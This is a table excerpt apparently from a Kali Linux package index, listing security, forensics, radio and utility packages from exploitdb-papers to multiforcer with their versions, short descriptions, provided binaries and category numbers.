| exploitdb-papers | 20221122-0kali1 | The Exploit Database's archive of papers & ezines | exploitdb-papers | 6 |
| ext3grep | 0.10.2-6 | tool to help recover deleted files on ext3 filesystems | ext3grep | 15 |
| ext4magic | 0.3.2-15 | recover deleted files from ext3 or ext4 partitions | ext4magic | 15 |
| extundelete | 0.2.4-3+b2 | utility to recover deleted files from ext3/ext4 partition | extundelete | 15 |
| eyewitness | 20230525.1+git20230720-0kali4 | Rapid web application triage tool | eyewitness geckodriver | 5 |
| faketime | 0.9.12-0.2 | Report faked system time to programs (command-line tool) | faketime | 8 |
| faraday | 5.26.0-0kali1 | Collaborative Penetration Test IDE | faraday faraday-beat faraday-manage faraday-server faraday-start faraday-stop faraday-worker faraday-worker-gevent python-faraday | 23 |
| faraday-agent-dispatcher | 3.2.1-0kali2 | helper to develop integrations with Faraday (Python 3) | faraday-dispatcher | 23 |
| faraday-cli | 2.2.2-0kali1 | Faraday on the terminal | faraday-cli | 23 |
| fatcat | 1.1.1-4 | FAT filesystem explore, extract, repair, and forensic tool | fatcat | 15 |
| fcrackzip | 1.0-12 | password cracker for zip archives | fcrackzip fcrackzipinfo | 7 |
| fern-wifi-cracker | 3.6-0kali1 | Automated Wi-Fi cracker | fern-wifi-cracker | 17 |
| feroxbuster | 2.14.0-0kali1 | fast, simple, recursive content discovery tool written in Rust | feroxbuster | 5 |
| ferret-sidejack | 3.0.1-1kali11 | Monitors data and extracts interesting data | ferret-sidejack | 16 |
| ffuf | 2.3.0-1 | Fast web fuzzer written in Go (program) | ffuf | 5 |
| fierce | 1.6.0-2 | Domain DNS scanner | fierce | 2 |
| fiked | 0.0.5-1kali8+b1 | Cisco VPN attack tool | fiked | 16 |
| finalrecon | 1.1.8-0kali1 | fast and simple Python script for web reconnaissance | finalrecon | 1 |
| findomain | 11.0.0-beta.2-0kali2 | Fastest and most complete solution for domain recognition | findomain | 1 |
| firewalk | 5.0-6+b1 | active reconnaissance network security tool | firewalk | 3 |
| firmware-mod-kit | 0.99+git20190714-0kali4 | Deconstruct and reconstruct firmware images | (library or data) | 19 |
| flameshot | 14.0.0-4 | Powerful yet simple-to-use screenshot software | flameshot | 25 |
| flashrom | 1.8.0-2 | Identify, read, write, erase, and verify BIOS/ROM/flash chips | flashrom | 19 |
| fluxion | 6.39-0kali2 | security auditing and social-engineering research tool | fluxion | 17 |
| foremost | 1.5.7-12+b1 | forensic program to recover lost files | foremost | 15 |
| forensic-artifacts | 20230928-2 | knowledge base of forensic artifacts (data files) | (library or data) | 15 |
| forensics-colorize | 1.1-7 | show differences between files using color graphics | colorize filecompare | 15 |
| fping | 5.6-1 | sends ICMP ECHO_REQUEST packets to network hosts | fping fping6 | 3 |
| fragrouter | 1.7-3kali6 | IDS evasion toolkit | fragrouter | 3 |
| framework2 | 2.0-1kali3 | Metasploit Framework 2 | framework2 | 6 |
| freeradius | 3.2.11+dfsg-1 | high-performance and highly configurable RADIUS server | checkrad freeradius rad_counter raddebug radmin rlm_sqlippool_tool | 17 |
| freeradius-wpe | 3.2.10+dfsg-1kali1+b1 | FreeRadius Wireless Pawn Edition | freeradius-wpe | 17 |
| freerdp-x11 | 3.34.1+dfsg-2 | RDP client for Windows Terminal Services (X11 client) | xfreerdp | 4 |
| ftester | 1.0-1kali3 | Tool for testing firewalls and Intrusion Detection System (IDS) | freport ftest ftestd | 3 |
| fwbuilder | 5.3.7-8+b2 | Firewall administration tool GUI | fwb_compile_all fwb_iosacl fwb_ipf fwb_ipfw fwb_ipt fwb_pf fwb_pix fwb_procurve_acl fwbedit fwbuilder | 23 |
| galleta | 1.0+20040505-12 | Internet Explorer cookie forensic analysis tool | galleta | 15 |
| gdb | 18.1-3 | GNU Debugger | gcore gdb gdb-add-index gdbtui gstack | 12 |
| gdb-multiarch | 18.1-3 | GNU Debugger (with support for multiple architectures) | gdb-multiarch | 12 |
| gdb-peda | 1.2-0kali2 | Python Exploit Development Assistance for GDB | (library or data) | 12 |
| gdisk | 1.0.10-3 | GPT fdisk text-mode partitioning tool | cgdisk fixparts gdisk sgdisk | 15 |
| gef | 2026.01-0kali2 | modern experience for GDB with advanced debugging capabilities | gef | 12 |
| gemini-cli | 0.58.0-0kali1 | open-source AI agent | gemini-cli | 25 |
| genisoimage | 9:1.1.11-5 | Creates ISO-9660 CD-ROM filesystem images | devdump dirsplit genisoimage geteltorito isodump isoinfo isovfy mkisofs mkzftree | 25 |
| getallurls | 1.0.7-0kali1 | fetch known URLs from AlienVault's Open Threat Exchange (gau) | getallurls | 1 |
| getsploit | 2.0.2-0kali1 | Command line utility for searching and downloading exploits | getsploit | 6 |
| ghidra | 12.2+ds-0kali2 | Software Reverse Engineering Framework | ghidra | 12 |
| git | 1:2.53.0-1 | fast, scalable, distributed revision control system | git git-receive-pack git-shell git-upload-archive git-upload-pack scalar | 25 |
| gitleaks | 8.26.0-1+b2 | protect and discover secrets using Gitleaks 🔑 (program) | gitleaks | 1 |
| gitxray | 1.0.20-0kali1 | Scan GitHub repositories and contributors to collect data | gitxray | 1 |
| gnuradio | 3.10.12.0-6+b7 | GNU Radio Software Radio Toolkit | dial_tone display_qt gnuradio-companion gnuradio-config-info gr-ctrlport-monitor gr-perf-monitorx gr_filter_design gr_modtool gr_plot gr_plot_const gr_plot_fft gr_plot_iq gr_plot_psd gr_plot_qt gr_read_file_metadata grcc polar_channel_construction tags_demo uhd_fft uhd_rx_cfile uhd_rx_nogui uhd_siggen uhd_siggen_gui | 18 |
| gobuster | 3.8.2-1 | high-performance discovery tool for directories, DNS and cloud storage | gobuster | 5 |
| godoh | 1.6+git20200517-0kali3 | DNS-over-HTTPS Command & Control Proof of Concept | godoh | 11 |
| golang-github-binject-go-donut | 0.0~git20201215.d947cf4-0kali1 | Donut Injector in Go | go-donut | 6 |
| goldeneye | 1.2.0+git20191230-2 | HTTP DoS test tool | goldeneye | 24 |
| goofile | 1.6+git20190819-0kali2 | Command line filetype search | goofile | 1 |
| google-nexus-tools | 2.3-0kali7 | ADB and Fastboot for use with Nexus devices | nexus-adb nexus-fastboot | 12 |
| gophish | 0.12.1-0kali6 | Open-Source Phishing Toolkit | gophish gophish-start gophish-stop | 22 |
| goshs | 2.1.9-0kali1 | SimpleHTTPServer written in Go | goshs | 10 |
| gospider | 1.1.6-0kali1 | Fast web spider written in Go | gospider | 5 |
| gowitness | 3.2.2-0kali2 | Web screenshot utility using Chrome Headless | gowitness | 5 |
| gpart | 1:0.3-10 | Guess PC disk partition table, find lost partitions | gpart | 15 |
| gparted | 1.8.0-1 | GNOME partition editor | gparted | 15 |
| gpp-decrypt | 0.1-1kali3 | Group Policy Preferences decrypter | gpp-decrypt | 7 |
| gqrx-sdr | 2.17.7-1+b1 | Software defined radio receiver | gqrx | 18 |
| gr-iqbal | 0.38.3-1+b1 | GNU Radio Blind IQ imbalance estimator and correction | (library or data) | 18 |
| gr-osmosdr | 0.2.6-6+b3 | GNU Radio blocks from the OsmoSDR project | osmocom_fft osmocom_siggen_nogui | 18 |
| graudit | 4.1-1 | grep rough audit - source code auditing tool | graudit | 23 |
| greenbone-feed-sync | 25.5.0-1 | New script for syncing the Greenbone Community Feed (Python 3) | greenbone-certdata-sync greenbone-feed-sync greenbone-nvt-sync greenbone-scapdata-sync | 23 |
| grokevt | 0.5.0-6.1 | scripts for reading Microsoft Windows event log files | grokevt-addlog grokevt-builddb grokevt-dumpmsgs grokevt-findlogs grokevt-parselog grokevt-ripdll | 15 |
| gsad | 27.2.0-3 | remote network security auditor - web interface | gsad | 23 |
| gsocket | 1.4.43-5 | Allows two machines on different networks to communicate with each other | blitz gs-mount gs-netcat gs-sftp gsocket | 10 |
| gss-ntlmssp | 1.3.1-1 | GSSAPI NTLMSSP Mechanism -- MIT GSSAPI plugin | (library or data) | 8 |
| gtkhash | 1.5-3 | GTK+ utility for computing checksums and more | gtkhash | 14 |
| guymager | 0.8.13-3 | Forensic imaging tool based on Qt | guymager | 15 |
| gvm | 25.04.3 | remote network security auditor - metapackage and useful scripts | gvm-check-setup gvm-setup gvm-start gvm-stop | 23 |
| gvm-tools | 25.4.6-1 | Remote control the Greenbone Vulnerability Manager | gvm-cli gvm-pyshell gvm-script | 23 |
| gvmd | 26.41.0-1 | Manager Module of Greenbone Vulnerability Manager | gvmd | 23 |
| gvmd-common | 26.41.0-1 | architecture independent files for Greenbone Vulnerability Manager | gvm-manage-certs | 23 |
| h8mail | 2.5.6-0kali1 | email open source intelligence and breach hunting tool | h8mail | 1 |
| hackrf | 2026.01.3-1 | Software defined radio peripheral - utilities | hackrf_biast hackrf_clock hackrf_cpldjtag hackrf_debug hackrf_info hackrf_operacake hackrf_spiflash hackrf_sweep hackrf_transfer | 18 |
| hak5-wifi-coconut | 1.1.0-0kali2 | Userspace driver for the Hak5 Wi-Fi Coconut | wifi_coconut | 17 |
| hakrawler | 2.1-0kali1 | Web crawler designed for easy, quick discovery of endpoints and assets | hakrawler | 5 |
| hamster-sidejack | 2.0-1kali6 | Sidejacking tool | hamster-sidejack | 16 |
| hash-identifier | 1.2+git20180314-0kali3 | Tool to identify hash types | hash-identifier | 7 |
| hashcat | 8.1.0+ds1-1 | World's fastest and most advanced password recovery utility | hashcat | 7 |
| hashcat-utils | 1.10-0kali2 | Set of small utilities for advanced password cracking | (library or data) | 7 |
| hashdeep | 4.4+git20170824+ds-1 | recursively compute hashsums or piecewise hashings | hashdeep md5deep sha1deep sha256deep tigerdeep whirlpooldeep | 15 |
| hashid | 3.1.4-5 | Identify the different types of hashes used to encrypt data | hashid | 7 |
| hashrat | 1.25+ds-2 | hashing tool supporting several hashes and recursivity | hashrat | 15 |
| havoc | 0.6~git20251218.c84f775-0kali1 | Modern and malleable post-exploitation C2 framework | havoc | 11 |
| hb-honeypot | 0.1.1-1kali5 | Heartbleed Honeypot Script | hb-honeypot hb_honeypot.pl | 4 |
| hcxdumptool | 7.1.2-1 | Small tool to capture packets from wlan devices | hcxdumptool hcxnmealog | 17 |
| hcxtools | 7.1.2-1 | Tools for converting captures to use with hashcat or John the Ripper | hcxeiutool hcxhash2cap hcxhashtool hcxpcapngtool hcxpmktool hcxpottool hcxpsktool hcxwltool whoismac wlancap2wpasec | 17 |
| heartleech | 0~git20140607.3ab1d60-0kali4 | Scanner detecting systems vulnerable to the heartbleed OpenSSL bug | heartleech | 4 |
| hekatomb | 1.5.14+git20240731.bdd53cf-0kali1 | Extract and decrypt all credentials from all domain computers | hekatomb | 8 |
| hexinject | 1.6-0kali3+b1 | Versatile packet injector and sniffer | hex2raw hexinject packets.tcl prettypacket | 16 |
| hexstrike-ai | 0.0~git20260803.d689933-0kali1 | AI-Powered MCP Cybersecurity Automation Platform | hexstrike_mcp hexstrike_server | 5 |
| hexwalk | 2.2.1+ds-1 | hex editor, viewer and binary analyzer | hexdig hexwalk | 12 |
| hoaxshell | 0.0~git20250119.e1bba89-0kali2 | Windows reverse shell payload generator and handler that abuses http(s) | hoaxshell | 6 |
| horst | 5.1-3+b1 | Highly Optimized Radio Scanning Tool | horst | 17 |
| hostapd-mana | 2.6.5+git20240805.8853d5a-0kali1 | featureful rogue access point | hostapd-mana hostapd-mana_cli | 17 |
| hostapd-wpe | 2.10+git20220310-0kali3 | Modified hostapd to facilitate AP impersonation attacks | hostapd-wpe hostapd-wpe_cli | 17 |
| hosthunter | 1.6-0kali4 | tool to discover and extract hostnames providing a set of target IP addresses | hosthunter | 1 |
| hostsman | 1.1.5-0kali4 | cross-platform command line tool for handling hosts files | hostsman | 2 |
| hotpatch | 0.2-1kali4 | Hot patches Linux executables with .so file injection | hotpatcher | 11 |
| hping3 | 3.a2.ds2-11~kali1 | Active Network Smashing Tool | hping3 | 3 |
| htshells | 0.1~git20131205-1kali3 | Self contained htaccess shells and attacks | htshells | 6 |
| httprint | 0.301-0kali4 | Web server fingerprinting tool | httprint | 5 |
| httprobe | 0.2-0kali1 | Take a list of domains and probe for working HTTP and HTTPS servers | httprobe | 5 |
| httpx-toolkit | 1.9.0-0kali2 | fast and multi-purpose HTTP toolkit | httpx-toolkit | 5 |
| httrack | 3.52.0-1 | Copy websites to your computer (Offline browser) | httrack | 5 |
| hubble | 1.20.4-0kali1 | Network, Service & Security Observability for Kubernetes using eBPF (program) | hubble | 21 |
| humble | 1.71-0kali1 | HTTP Headers Analyzer | humble | 5 |
| hurl | 2.1-0kali3 | Hexadecimal & URL encoder + decoder | hURL | 5 |
| hydra | 9.9-1 | very fast network logon cracker | dpl4hydra hydra hydra-wizard pw-inspector | 7 |
| hydra-gtk | 9.9-1 | very fast network logon cracker - GTK+ based GUI | xhydra | 7 |
| hyperion | 2.0-0kali4 | Runtime encrypter for 32-bit portable executables | (library or data) | 6 |
| i2c-tools | 4.4-3+b2 | heterogeneous set of I2C tools for Linux | ddcmon decode-dimms decode-edid decode-vaio i2c-stub-from-dump i2cdetect i2cdump i2cget i2cset i2ctransfer | 19 |
| iaxflood | 0.1-1kali5 | VoIP flooder tool | iaxflood | 20 |
| ibombshell | 0~git20201107-0kali2 | Dynamic Remote Shell | ibombshell | 11 |
| ident-user-enum | 1.0-0kali3 | Query ident to determine the owner of a TCP network process | ident-user-enum | 4 |
| ifenslave | 2.14 | configure network interfaces for parallel routing (bonding) | (library or data) | 16 |
| ike-scan | 1.9.5-2 | discover and fingerprint IKE hosts (IPsec VPN Servers) | ike-scan psk-crack | 3 |
| imhex | 1.38.1-0kali1 | Hex Editor for Reverse Engineers, Programmers | imhex imhex-updater | 12 |
| impacket-scripts | 1.10 | Links to useful impacket scripts examples | impacket-DumpNTLMInfo impacket-Get-GPPPassword impacket-GetADComputers impacket-GetADUsers impacket-GetLAPSPassword impacket-GetNPUsers impacket-GetUserSPNs impacket-addcomputer impacket-atexec impacket-changepasswd impacket-dacledit impacket-dcomexec impacket-describeTicket impacket-dpapi impacket-esentutl impacket-exchanger impacket-findDelegation impacket-getArch impacket-getPac impacket-getST impacket-getTGT impacket-goldenPac impacket-karmaSMB impacket-keylistattack impacket-lookupsid impacket-machine_role impacket-mimikatz impacket-mqtt_check impacket-mssqlclient impacket-mssqlinstance impacket-net impacket-ntfs-read impacket-ntlmrelayx impacket-owneredit impacket-ping impacket-ping6 impacket-psexec impacket-raiseChild impacket-rbcd impacket-rdp_check impacket-reg impacket-registry-read impacket-rpcmap impacket-sambaPipe impacket-services impacket-smbclient impacket-smbexec impacket-smbserver impacket-sniff impacket-sniffer impacket-split impacket-ticketConverter impacket-ticketer impacket-tstool impacket-wmipersist impacket-wmiquery | 8 |
| inetsim | 1.3.2+dfsg.1-8 | Software suite for simulating common internet services | inetsim | 16 |
| inspectrum | 0.4.0-3 | tool for visualising captured radio signals | inspectrum | 18 |
| inspy | 3.0.0-0kali4 | LinkedIn enumeration tool | inspy | 1 |
| instaloader | 4.15.1+ds-1 | Instagram automatic photo downloader | instaloader | 1 |
| intrace | 1.6-0kali2 | Traceroute-like application piggybacking on existing TCP connections | intrace | 3 |
| inviteflood | 2.0-1kali4 | SIP/SDP INVITE message flooding over UDP/IP | inviteflood | 20 |
| iodine | 0.9.1+dfsg-1 | tool for tunneling IPv4 data through a DNS server | iodine iodine-client-start iodined | 10 |
| ipmitool | 1.8.19-10.1 | utility for IPMI control with kernel driver or LAN interface (daemon) | ipmievd ipmitool | 4 |
| ipv6toolkit | 2.2-0kali1 | IPv6 assessment and troubleshooting tools | addr6 blackhole6 flow6 frag6 icmp6 jumbo6 messi mldq6 na6 ni6 ns6 path6 ra6 rd6 rs6 scan6 script6 tcp6 udp6 | 3 |
| irpas | 0.10-10 | Internetwork Routing Protocol Attack Suite | ass cdp dfkaa dhcpx file2cable hsrp icmp_redirect igrp inetmask irdp irdpresponder itrace netenum protos tctrace timestamp | 3 |
| ismtp | 1.6+git20190922-0kali2 | SMTP user enumeration and testing tool | ismtp | 4 |
| isr-evilgrade | 3.0.0-0kali1 | Evilgrade framework | evilgrade | 6 |
| ivre | 0.9.21-0kali1 | network recon framework IVRE or DRUNK | ivre | 3 |
| iw | 6.17-1 | tool for configuring Linux wireless devices | iw | 16 |
| jadx | 1.5.7-0kali1 | Dex to Java decompiler | jadx jadx-gui | 12 |
| javasnoop | 1.1-rc2-1kali4 | Intercept Java applications locally | javasnoop | 6 |
| jboss-autopwn | 0.1-1kali2 | JBoss script for obtaining remote shell access | jboss-linux jboss-win | 5 |
| jd-gui | 1.6.6-0kali1 | GUI Java .class decompiler | jd-gui | 12 |
| john | 1.9.0-Jumbo-1+git20261116-0kali1 | active password cracking tool | SIPdump base64conv bitlocker2john calc_stat cprepair dmg2john eapmd5tojohn genmkvpwd gpg2john hccap2john john keepass2john mailer mkvcalcproba putty2john racf2john rar2john raw2dyna tgtsnarf uaf2john unafs undrop unique unshadow vncpcap2john wpapcap2john zip2john | 7 |
| johnny | 2.2+git20160807-0kali2+b1 | GUI for John the Ripper | johnny | 7 |
| joomscan | 0.0.7-0kali2 | OWASP Joomla Vulnerability Scanner Project | joomscan | 5 |
| joplin | 3.7.1+ds-0kali1 | open source note taking and to-do application | joplin | 25 |
| jsbeautifier | 2.0.3-1 | JavaScript unobfuscator and beautifier | js-beautify-py | 25 |
| jsp-file-browser | 1.2-0kali5 | File browser java server page | jsp-file-browser | 6 |
| jsql-injection | 0.115-0kali1 | Java tool for automatic database injection | jsql jsql-injection | 5 |
| kali-menu | 2026.4.2 | Kali Linux custom menu | (library or data) | 25 |
| kali-tweaks | 2026.2.0 | tool to adjust advanced configuration settings for Kali Linux | kali-tweaks | 25 |
| kalibrate-rtl | 0.4.1+git20191125-0kali2+b2 | Calculate local oscillator frequency offset using GSM base stations | kal | 18 |
| katana | 1.9.0-0kali1 | Next-generation crawling and spidering framework. | katana | 5 |
| keepassxc-full | 2.8.0+dfsg1-1 | Cross Platform Password Manager | keepassxc keepassxc-cli keepassxc-proxy | 7 |
| kerberoast | 0.0~git20221231.cc5aa6e-0kali1 | tools for attacking MS Kerberos implementations | kerberoast | 8 |
| kismet | 2026.10.R1-0kali1 | wireless network and device detector (metapackage) | (library or data) | 17 |
| kismet-capture-antsdr-droneid | 2026.10.R1-0kali1 | capture driver for Kismet | kismet_cap_antsdr_droneid | 17 |
| kismet-capture-catsniffer-zigbee | 2026.10.R1-0kali1 | Kismet capture driver catsniffer zigbee | kismet_cap_catsniffer_zigbee | 17 |
| kismet-capture-cell-at | 2026.10.R1-0kali1 | Kismet capture driver cell at | kismet_cap_cell_at kismet_usbserial | 17 |
| kismet-capture-cell-diag | 2026.10.R1-0kali1 | Kismet capture driver cell diag | kismet_cap_cell_diag | 17 |
| kismet-capture-common | 2026.10.R1-0kali1 | Kismet Capture common helper | (library or data) | 17 |
| kismet-capture-freaklabs-zigbee | 2026.10.R1-0kali1 | Kismet Freaklabs Zigbee datasource | kismet_cap_freaklabs_zigbee | 17 |
| kismet-capture-hak5-wifi-coconut | 2026.10.R1-0kali1 | Kismet capture helper for WiFi Coconut | kismet_cap_hak5_wifi_coconut | 17 |
| kismet-capture-linux-bluetooth | 2026.10.R1-0kali1 | Kismet Linux Bluetooth capture helper | kismet_cap_linux_bluetooth | 17 |
| kismet-capture-linux-wifi | 2026.10.R1-0kali1 | Kismet Linux Wi-Fi capture helper | kismet_cap_linux_wifi | 17 |
| kismet-capture-lorapipe | 2026.10.R1-0kali1 | Kismet capture driver lorapipe | kismet_cap_lorapipe | 17 |
| kismet-capture-mm8108-halow | 2026.10.R1-0kali1 | Kismet capture driver mm8108 halow | kismet_cap_mm8108_halow | 17 |
| kismet-capture-nrf-51822 | 2026.10.R1-0kali1 | Kismet NRF51822 BTLE Sniffer capture helper | kismet_cap_nrf_51822 | 17 |
| kismet-capture-nrf-52840 | 2026.10.R1-0kali1 | Kismet NRF52840 BTLE Sniffer capture helper | kismet_cap_nrf_52840 | 17 |
| kismet-capture-nrf-mousejack | 2026.10.R1-0kali1 | Kismet nRF MouseJack capture helper | kismet_cap_nrf_mousejack | 17 |
| kismet-capture-nxp-kw41z | 2026.10.R1-0kali1 | Kismet NXP KW41Z BTLE and Zigbee Sniffer capture helper | kismet_cap_nxp_kw41z | 17 |
| kismet-capture-radiacode-usb | 2026.10.R1-0kali1 | capture driver for Kismet, radiacode usb | kismet_cap_radiacode_usb | 17 |
| kismet-capture-rtl433 | 2026.10.R1-0kali1 | Kismet rtl_433 datasource | kismet_cap_sdr_rtl433 | 17 |
| kismet-capture-rtladsb | 2026.10.R1-0kali1 | Kismet rtladsb datasource | kismet_cap_sdr_rtladsb | 17 |
| kismet-capture-rtlais | 2026.10.R1-0kali1 | Kismet capture driver rtl ais | kismet_cap_sdr_rtlais | 17 |
| kismet-capture-rtlaisadsb | 2026.10.R1-0kali1 | Kismet capture driver rtl aisadsb | kismet_cap_sdr_rtlaisadsb | 17 |
| kismet-capture-rz-killerbee | 2026.10.R1-0kali1 | Kismet Killerbee Sniffer capture helper | kismet_cap_rz_killerbee | 17 |
| kismet-capture-serial-radview | 2026.10.R1-0kali1 | Kismet capture driver serial radview | kismet_cap_serial_radview | 17 |
| kismet-capture-sniffle-ble | 2026.10.R1-0kali1 | Kismet capture driver sniffle ble | kismet_cap_sniffle_ble | 17 |
| kismet-capture-ti-cc-2531 | 2026.10.R1-0kali1 | Kismet TICC2531 802.15.4 Zigbee Sniffer capture helper | kismet_cap_ti_cc_2531 | 17 |
| kismet-capture-ti-cc-2540 | 2026.10.R1-0kali1 | Kismet TICC2540 BTLE Sniffer capture helper | kismet_cap_ti_cc_2540 | 17 |
| kismet-capture-ubertooth-one | 2026.10.R1-0kali1 | Kismet Ubertooth One BT Sniffer capture helper | kismet_cap_ubertooth_one | 17 |
| kismet-capture-usbwifi | 2026.10.R1-0kali1 | Kismet capture driver usbwifi | kismet_cap_usbwifi | 17 |
| kismet-capture-wch-ble-analyzer-pro | 2026.10.R1-0kali1 | Kismet capture driver wch ble analyzer pro | kismet_cap_wch_ble_analyzer_pro | 17 |
| kismet-core | 2026.10.R1-0kali1 | Kismet Core wireless network and device detector | kismet kismet_cap_kismetdb kismet_cap_pcapfile kismet_server | 17 |
| kismet-logtools | 2026.10.R1-0kali1 | wireless network and device detector | kismetdb_clean kismetdb_dump_devices kismetdb_statistics kismetdb_strip_packets kismetdb_to_atlog kismetdb_to_celllog kismetdb_to_cellndjson kismetdb_to_gpx kismetdb_to_hdlc kismetdb_to_kml kismetdb_to_pcap kismetdb_to_wiglecsv | 17 |
| knockd | 0.8-2+b6 | small port-knock daemon | knock knock_helper_ipt.sh knockd | 4 |
| knocker | 0.7.1-6+b1 | Simple and easy to use TCP security port scanner | knocker | 3 |
| koadic | 0~git20210412-0kali5 | Windows post-exploitation rootkit | koadic | 11 |
| koi | 0.12.8-0kali1 | Multi-session reverse shell handler | koi koifuscator koireview | 6 |
| kpcli | 4.1.3-1 | command line interface to KeePassX password manager databases | kpcli | 7 |
| krbrelayx | 0.0~git20261023.dd22943-0kali2 | Kerberos relaying and unconstrained delegation abuse toolkit | addspn dnstool krbrelayx printerbug | 8 |
| kubernetes-helm | 4.3.0+ds1-0kali1 | tool for managing Charts (helm) | helm | 21 |
| kustomize | 5.8.1+ds-1 | Customization of Kubernetes YAML configurations (program) | kustomize | 21 |
| lapsdumper | 0+git20221207-0kali1 | Tool that dumps LAPS passwords | lapsdumper | 8 |
| laudanum | 1.0+r36-0kali6 | Collection of injectable web files | laudanum | 6 |
| lbd | 0.4-1kali3 | Load balancer detector | lbd | 3 |
| ldeep | 2.0.4-0kali1 | In-depth ldap enumeration utility | ldeep | 8 |
| legba | 1.3.0-0kali2 | Multiprotocol credentials bruteforcer / password sprayer and enumerator | legba | 7 |
| legion | 0.8.1-0kali1 | semi-automated network penetration testing tool | legion | 3 |
| libc6-armhf-cross | 2.43-3cross8 | GNU C Library: Shared libraries (for cross-compiling) | (library or data) | 12 |
| libemail-outlook-message-perl | 0.921-1 | module for reading Outlook .msg files | msgconvert | 15 |
| libfindrtp | 0.4b-1kali3 | Library required by multiple VoIP tools | (library or data) | 20 |
| libhivex-bin | 1.3.24-3+b4 | utilities for reading and writing Windows Registry hives | hivexget hivexml hivexsh | 15 |
| libimage-exiftool-perl | 13.55+dfsg-1 | library and program to read and write meta information in multimedia files | exiftool | 14 |
| libsmali-java | 2.5.2.git2771eae-5 | assembler/disassembler for Android's dex format | baksmali smali | 12 |
| ligolo-mp | 2.2.1-0kali1 | Multiplayer pivoting solution | ligolo-mp ligolo-mp-client | 10 |
| ligolo-ng | 0.9.3-0kali1 | Advanced, yet simple, tunneling/pivoting tool that uses a TUN interface | ligolo-agent ligolo-proxy | 10 |
| ligolo-ng-common-binaries | 0.9.3-0kali1 | Prebuilt binaries for Advanced ligolo-ng | ligolo-ng-common-binaries | 10 |
| linkedin2username | 0.30-0kali3 | Generate username lists for companies on LinkedIn | linkedin2username | 1 |
| linux-exploit-suggester | 1.1-0kali2 | LES: Linux privilege escalation auditing tool | linux-exploit-suggester | 9 |
| llm-tools-nmap | 0.0~git20250612.36818ca-0kali1 | plugin for LLM tool hat provides Nmap network scanning capabilities | (library or data) | 25 |
| lvm2 | 2.03.31-2+b2 | Linux Logical Volume Manager | fsadm lvchange lvconvert lvcreate lvdisplay lvextend lvm lvmconfig lvmdiskscan lvmdump lvmpolld lvmsadc lvmsar lvreduce lvremove lvrename lvresize lvs lvscan pvchange pvck pvcreate pvdisplay pvmove pvremove pvresize pvs pvscan vgcfgbackup vgcfgrestore vgchange vgck vgconvert vgcreate vgdisplay vgexport vgextend vgimport vgimportclone vgmerge vgmknodes vgreduce vgremove vgrename vgs vgscan vgsplit | 25 |
| lynis | 3.1.7-1 | security auditing tool for Unix based systems | lynis | 9 |
| mac-robber | 1.02-14 | collects data about allocated files in mounted filesystems | mac-robber | 15 |
| macchanger | 1.7.0-6 | utility for manipulating the MAC address of network interfaces | macchanger | 16 |
| magicrescue | 1.1.10+dfsg-3 | recover files by looking for magic bytes | dupemap magicrescue magicsort | 15 |
| maltego | 4.15.0-0kali1 | Open source intelligence and forensics application | maltego | 1 |
| maltego-teeth | 1.0+20201218-0kali4 | Set of offensive Maltego transforms | (library or data) | 1 |
| mariadb-client-core | 1:11.8.9+ds-4 | MariaDB database core client binaries | mariadb mariadb-check mariadb-migrate-config-file my_print_defaults mysql | 4 |
| maryam | 2.5.3-0kali2 | OWASP Maryam is a modular/optional open source framework bas | maryam | 1 |
| maskprocessor | 0.73+git20170609.1708898-4 | high-performance word generator with a per-position configurable charset | mp32 mp64 | 7 |
| masscan | 2:1.3.2+ds1-2 | TCP port scanner | masscan | 3 |
| massdns | 1.1.0-0kali2 | high-performance DNS stub resolver | massdns | 2 |
| mc | 3:4.8.33-1.1 | Midnight Commander - a powerful file manager | mc mcdiff mcedit mcview | 25 |
| mcp-kali-server | 0.0~git20260317.00154c0-0kali3 | API bridge connecting MCP Clients to the API server | kali-server-mcp mcp-server | 25 |
| mdbtools | 1.0.1-0.1+b2 | JET / MS Access database (MDB) tools | mdb-array mdb-count mdb-export mdb-header mdb-hexdump mdb-import mdb-json mdb-parsecsv mdb-prop mdb-queries mdb-schema mdb-sql mdb-tables mdb-ver | 4 |
| mdk3 | 6.0-9 | Wireless attack tool for IEEE 802.11 networks | mdk3 | 17 |
| mdk4 | 4.2-5+b1 | Wireless attack tool for IEEE 802.11 networks | mdk4 | 17 |
| medusa | 2.3-4 | fast, parallel, modular, login brute-forcer for network services | medusa | 7 |
| memdump | 1.01-9 | utility to dump memory contents to standard output | memdump | 15 |
| mercurial | 7.2.6-2 | easy-to-use, scalable distributed version control system | chg hg | 25 |
| merlin-agent | 2.5.1-0kali1 | Cross-platform post-exploitation HTTP/2 Command & Control agent | merlin-agent | 11 |
| merlin-server | 2.2.2-0kali1 | Cross-platform post-exploitation HTTP/2 Command & Control server | merlinserver | 11 |
| metacam | 1.2-15 | extract EXIF information from digital camera files | metacam | 14 |
| metagoofil | 1:1.2.0+git20221009-0kali1 | Tool designed for extracting metadata of public documents | metagoofil | 1 |
| metasploit-framework | 6.5.15-0kali1 | Framework for exploit development and vulnerability research | msf-egghunter msf-exe2vba msf-exe2vbs msf-find_badchars msf-halflm_second msf-hmac_sha1_crack msf-java_deserializer msf-jsobfu msf-makeiplist msf-md5_lookup msf-metasm_shell msf-msf_irb_shell msf-nasm_shell msf-pattern_create msf-pattern_offset msf-pdf2xdp msf-virustotal | 6 |
| metasploitmcp | 0.0~git20260205.afc792d-0kali1 | MCP Server for Metasploit | metasploitmcp | 6 |
| mimikatz | 2.2.0-git20220919-0kali1 | Uses admin rights on Windows to display passwords in plaintext | mimikatz | 8 |
| minicom | 2.11.1-2 | menu-driven serial communication program | ascii-xfr minicom runscript xminicom | 19 |
| miredo | 1.2.6-7.2 | Teredo IPv6 tunneling through NATs | miredo miredo-checkconf teredo-mire | 10 |
| missidentify | 1.0-12 | find win32 applications | missidentify | 15 |
| mitm6 | 0.3.0-0kali1 | pwning IPv4 via IPv6 | mitm6 | 8 |
| mitmproxy | 12.3.1-0kali1 | SSL-capable man-in-the-middle HTTP proxy | mitmdump mitmproxy mitmweb | 5 |
| mongo-tools | 100.9.1+ds1-0kali1 | MongoDB tools (program) | bsondump mongodump mongoexport mongofiles mongoimport mongorestore mongostat | 4 |
| mpack | 1.6-19 | tools for encoding/decoding MIME messages | mpack munpack | 15 |
| msfpc | 1.4.5-0kali3 | MSFvenom Payload Creator (MSFPC) | msfpc | 6 |
| msitools | 0.106+repack-3 | Windows Installer file manipulation tool | msibuild msidiff msidump msiextract msiinfo | 15 |
| mssqlpwner | 1.3.2+git20261008.c791b84-0kali1 | Advanced and versatile pentesting tool | mssqlpwner | 4 |
| multiforcer | 1.31-1kali2 | GPU accelerated password cracking tool | multiforcer showconfig-opencl | 7 |
